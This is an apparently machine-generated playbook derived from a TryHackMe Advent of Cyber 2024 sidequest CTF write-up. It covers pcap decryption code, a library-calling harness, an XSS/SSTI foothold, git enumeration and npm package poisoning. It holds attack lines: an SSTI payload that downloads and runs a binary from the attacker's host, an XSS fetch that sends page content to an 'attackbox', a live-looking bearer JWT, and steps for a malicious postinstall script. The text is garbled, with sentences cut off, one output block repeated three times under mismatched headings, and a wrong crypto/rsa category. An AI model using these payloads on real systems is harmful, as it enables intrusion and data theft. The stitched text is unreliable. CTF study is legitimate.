# Advent of Cyber 2024 Sidequest

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9A51A1EEE09A8B7D`
> Repository: ChrisPritchard/ctf-writeups
> Original path: tryhackme-rooms/adventofcyber24sidequest.md
> Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/adventofcyber24sidequest.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** TryHackMe
**Difficulty:** 

## Description

The main challenge was about a command and control setup, and involved finding git repos. In the github account there was the code for the C2 server, which leaked some information: that it was built with Flask, the secret key used for sessions, and the username. By scanning the server you could find the C2 instance on some high port. Then, using the leaked secret key and username you could forge a session key using a tool like flask-unsign. Once you had access to the dashboard, the keycard was displayed multiple times in a table on the main page.

## Concept

The main challenge was about a command and control setup, and involved finding git repos. In the github account there was the code for the C2 server, which leaked some information: that it was built with Flask, the secret key used for sessions, and the username. By scanning the server you could find the C2 instance on some high port. Then, using the leaked secret key and username you could forge a session key using a tool like flask-unsign. Once you had access to the dashboard, the keycard was displayed multiple times in a table on the main page.

## Objective

Reproduce the documented solution for Advent of Cyber 2024 Sidequest and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Sidequest
- Keycard
- foothold via ssti
- enumeration and git

## Tools

curl, wget, netcat, python, pwntools, objdump, strings, file, wireshark, openssl, ghidra, git, docker, bloodhound, evil-winrm, dig

## Phases

### analysis: Sidequest

The sidequest presented an evidence zip file, which the keycard's password would unlock. Inside was a pcap. Reviewing the captured traffic, several things could be seen: there was a scan, filling up most of the first half of the pcap a small amount of http traffic back and forth, where you can find the password for one of the earlier sidequest questions (this password can also be found via strings pcap | grep password as the http traffic is unencrypted) a few binaries are exchanged (use export o

```python
import hashlib
from Crypto.Cipher import AES

class PELContext:
    def __init__(self, secret_key: bytes, iv: bytes):
        if len(iv) != 20:
            raise ValueError("IV must be 20 bytes long.")
        
        sha1 = hashlib.sha1()
        sha1.update(secret_key)
        sha1.update(iv)
        buffer = sha1.digest()

        self.aes_key = buffer[:16]

        self.k_ipad = bytearray(64)
        self.k_opad = bytearray(64)

        for i in range(64):
            self.k_ipad[i] = 0x36
            self.k_opad[i] = 0x5C

        for i in range(len(buffer)):
            self.k_ipad[i] ^= buffer[i]
            self.k_opad[i] ^= buffer[i]

        self.last_ciphertext = iv[:16]
        self.packet_counter = 0

    def decrypt_message(self, packet: bytes):
        if len(packet) <= 20:
            raise ValueError("Packet is too short to contain ciphertext and HMAC.")
        
        ciphertext = packet[:-20]
        received_hmac = packet[-20:]

        counter_bytes = self.packet_counter.to_bytes(4, byteorder='big')
        ipad_digest = hashlib.sha1(self.k_ipad + ciphertext + counter_bytes).digest()
        hmac = hashlib.sha1(self.k_opad + ipad_digest).digest()

        if hmac != received_hmac:
            raise ValueError("HMAC verification failed.")

        aes_cipher = AES.new(self.aes_key, AES.MODE_CBC, self.last_ciphertext)
        plaintext = aes_cipher.decrypt(ciphertext)

        msg_len = (plaintext[0] << 8) + plaintext[1]
        message = plaintext[2:2 + msg_len]

        self.last_ciphertext = ciphertext[-16:]
        self.packet_counter += 1

        return message

def setup_context(secret_key: str, iv: bytes):
    context = PELContext(secret_key.encode('utf-8'), iv)
    return context

# Example usage
secret_key = "SuP3RSeCrEt"

ivs = bytes.fromhex(
    "26f321efd8ee637c408657b6fd94059e33191e953a41611cb0b4b3a0f889f679616120961d87f683"
)

# Split the initial IVs
iv_client = ivs[:20]
iv_server = ivs[20:]

client_context = setup_context(secret_key, iv_client)
server_context = setup_context(secret_key, iv_server)

def decrypt_client(message):
    decoded_client_message = client_context.decrypt_message(message)
    print("Decoded Client Message (bytes):", decoded_client_message)
    print("Decoded Client Message (hex):", decoded_client_message.hex())

def decrypt_server(message):
    decoded_server_response = server_context.decrypt_message(message)
    print("Decoded Server Response (bytes):", decoded_server_response)
    print("Decoded Server Response (hex):", decoded_server_response.hex())
```

**Expected:** returns a zip file.

### analysis: Keycard

The main challenge involved exploiting a game. Given you have access to the server, you can grab the game binary and (via ldd) find its shared libraries, specifically libaocgame.so. If you get these off the machine (e.g. with a python webserver) and open them in ghidra or similar, you will find libaocgame has a getkeycard function that, when provided with the input argument "one_two_three_four_five" will create a zipfile with the keycard. The zip file is encrypted, but there is a password in the

```c
#include 
#include 
#include 

typedef uint64_t (*createKeycard_t)(char *);

int main()
{
    const char *library_path = "./libaocgame.so";

    void *handle = dlopen(library_path, RTLD_LAZY);
    if (!handle)
    {
        fprintf(stderr, "Error loading library: %s\n", dlerror());
        return 1;
    }

    dlerror();

    createKeycard_t createKeycard = (createKeycard_t)dlsym(handle, "_Z14create_keycardPKc");
    const char *error = dlerror();
    if (error != NULL)
    {
        fprintf(stderr, "Error loading function: %s\n", error);
        dlclose(handle);
        return 1;
    }

    char input[] = "one_two_three_four_five";
    uint64_t result = createKeycard(input);
    printf("create_keycard returned: 0x%lx (%lu)\n", result, result);
    dlclose(handle);

    return 0;
}
```

### exploitation: foothold via ssti

To get a foothold, you can exploit stored XSS and SSTI on the uat site: there is a contact form where you can submit a message that gets viewed once a minute. By using a payload like: and then hosting a script js on your attack box, you can use the XSS to enumerate the machine. E.g. putting something like fetch('attackbox?x=' + btoa(document.body.outerHTML)) or similar you can exfiltrate the page content the admin is looking at. Cookies can't be extracted, but with a little enumeration you can f

```javascript
const formData = new URLSearchParams({
  title: "My New Wiki",
  markdownContent: `{{ ''.constructor.constructor('require("child_process").exec("wget {target_ip}:4444/c -O /tmp/c && chmod 777 /tmp/c && /tmp/c")')() }}`
});

fetch('/wiki', {
  method: 'POST',
  headers: {
    'Content-Type': 'application/x-www-form-urlencoded',
  },
  body: formData.toString(),
})
```

**Expected:** showing the SSTI vulnerability.

### enumeration: enumeration and git

Enumeration from here can be tricky, as the box is quite tightly locked down, but a few facts are discovered: on this container there are three websites under /app: thehub-uat (with the contact form), thehub-int (with the wiki) and the under construction site. the machine's IP address is {target_ip}. There is a port 3000, 4873 and 5000 listening on {target_ip} (4873 is the verdaccio site) and there is 22 on {target_ip} by examining the source code of /app/bfc_thehubuat and both ps aux and netstat -

Documented artifact:
At this point I set up a proxy to the docker machine so I could use git from my attack box. I set the ssh command for git to use the backup key: `export GIT_SSH_COMMAND='ssh -i backup.key -o IdentitiesOnly=yes'` and could then checkout repos with `proxychains git clone git@{target_ip}:admint` - forwarding port 22 with chisel could work as well, or copying over a static git binary to the compromised machine maybe. I was using [reverse_ssh](https://github.com/NHAS/reverse_ssh) as my rev shell though, so was able to set up a standard ssh socks proxy on port 9050 and then use proxychains.

Of the repos available, admdev contains nothing interesting and the other three aside from `admint` we already have access to. `admint` though is interesting - by examining its index.js you can find a few facts:

- its hosted on port 3000, containing several POST endpoints. by running `curl -X POST {target_ip}:3000/restart-service`, you can confirm this site is on {target_ip} (i

**Expected:** 01ab15a97254:/app/bfc_thehubuat/assets/.git# cat config
[core]
        repositoryformatversion = 0
        filemode = true
        bare = false
        logallrefupdates = true
        ignorecase = true
        precomposeunicode = true
[remote "origin"]
        url = git@{target_ip}:bfcthehubuat
        fetch = +refs/heads/*:refs/remotes/origin/*
[branch "main"]
        remote = origin
        merge = refs/heads/main
[user]
        name = bfc_admin
        email = bfc_admin@bestfestivalcompany.thm
...
the admint service updates its jwks every minute so wait a while, then you can make a curl request with the bearer token, e.g.
...
4. create a package folder.
5. place in the package folder a malicious post install script, like this `exploit.js`:
...
6. next to this, place a `package.json` that will run this script:
...
hooks_wip also looks interesting. by cloning it with `proxychains git clone git@{target_ip}:hooks_wip` (after setting the git ssh command to use the root key) it contains a post-receive hook template that we can assume is used for the other repos:

### enumeration: enumeration and git (command 2)

Enumeration from here can be tricky, as the box is quite tightly locked down, but a few facts are discovered: on this container there are three websites under /app: thehub-uat (with the contact form), thehub-int (with the wiki) and the under construction site. the machine's IP address is {target_ip}. There is a port 3000, 4873 and 5000 listening on {target_ip} (4873 is the verdaccio site) and there is 22 on {target_ip} by examining the source code of /app/bfc_thehubuat and both ps aux and netstat -

Documented artifact:
if its working the response should be `{"error":"Missing host or serviceName value."}` (if it didn't work it will return 'forbidden' - ensure you have got all the pieces in place correctly.

#### redirection via dns and npm poisoning

at this point setting the auth token as env var can be useful: `export auth="eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6Im1jc2tpZHktYWRtIn0.Af1w1hFuK_tfgwGiMxe_fn_hP6qrYXLU2gG_v8PKT0ir26vkO5MTA3bzAghjfwxJfGCoLu4zg5BSCrffISyuzeB47UTNuiZ3zmkIQ9k_CNjjpW8U_UlfNhhBWSHd0zRQ19mrts9ho-JJyLlfCw8jQ-ELvk-cW0lgfup6GtQVAyObKEYtRGNXrg54L76JiCkqqMDoXCwT9G9DVprjdEIcQ-NI7pTK5Gml-YiqPv3nkQdd9cVWYgYOEGOfTEx0Xfn43a8NoFwP6aFRyyrEvx2kOWtOqFwQP64gX2BKAjeoYEGz0gPwFGESfnr0i4JeXyKyKYK-mdoTqw4jDbHjGxaVqA"`

the three end points each cause the admin service to connect to the target host over ssh, then run commands. modify-resolv for example simply sets the nameserver of server, replacing the content of /etc/resolve.conf. we can run a command like

**Expected:** 01ab15a97254:/app/bfc_thehubuat/assets/.git# cat config
[core]
        repositoryformatversion = 0
        filemode = true
        bare = false
        logallrefupdates = true
        ignorecase = true
        precomposeunicode = true
[remote "origin"]
        url = git@{target_ip}:bfcthehubuat
        fetch = +refs/heads/*:refs/remotes/origin/*
[branch "main"]
        remote = origin
        merge = refs/heads/main
[user]
        name = bfc_admin
        email = bfc_admin@bestfestivalcompany.thm
...
the admint service updates its jwks every minute so wait a while, then you can make a curl request with the bearer token, e.g.
...
4. create a package folder.
5. place in the package folder a malicious post install script, like this `exploit.js`:
...
6. next to this, place a `package.json` that will run this script:
...
hooks_wip also looks interesting. by cloning it with `proxychains git clone git@{target_ip}:hooks_wip` (after setting the git ssh command to use the root key) it contains a post-receive hook template that we can assume is used for the other repos:

### enumeration: enumeration and git (command 3)

Enumeration from here can be tricky, as the box is quite tightly locked down, but a few facts are discovered: on this container there are three websites under /app: thehub-uat (with the contact form), thehub-int (with the wiki) and the under construction site. the machine's IP address is {target_ip}. There is a port 3000, 4873 and 5000 listening on {target_ip} (4873 is the verdaccio site) and there is 22 on {target_ip} by examining the source code of /app/bfc_thehubuat and both ps aux and netstat -

Documented artifact:
7. use `npm pack` to create a the tgz file (or `tar -czf express-4.21.2.tgz package` from outside the package folder if you dont have npm installed)
8. calculate the sha1sum and sha512 integrity hashes: `sha1sum express-4.21.2.tgz` (npm pack will give you this already) and `openssl dgst -sha512 -binary express-4.21.2.tgz | openssl base64 -A`
9. update index.html with these hash values, and the path to your tarball if changed

the final folder structure should be like

**Expected:** 01ab15a97254:/app/bfc_thehubuat/assets/.git# cat config
[core]
        repositoryformatversion = 0
        filemode = true
        bare = false
        logallrefupdates = true
        ignorecase = true
        precomposeunicode = true
[remote "origin"]
        url = git@{target_ip}:bfcthehubuat
        fetch = +refs/heads/*:refs/remotes/origin/*
[branch "main"]
        remote = origin
        merge = refs/heads/main
[user]
        name = bfc_admin
        email = bfc_admin@bestfestivalcompany.thm
...
the admint service updates its jwks every minute so wait a while, then you can make a curl request with the bearer token, e.g.
...
4. create a package folder.
5. place in the package folder a malicious post install script, like this `exploit.js`:
...
6. next to this, place a `package.json` that will run this script:
...
hooks_wip also looks interesting. by cloning it with `proxychains git clone git@{target_ip}:hooks_wip` (after setting the git ssh command to use the root key) it contains a post-receive hook template that we can assume is used for the other repos:

## Source

- Repository: `ChrisPritchard/ctf-writeups`
- Path: `tryhackme-rooms/adventofcyber24sidequest.md`
- Commit: `44f7d6b618d32e84c253de469c92d5eaefad8602`
- URL: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/adventofcyber24sidequest.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
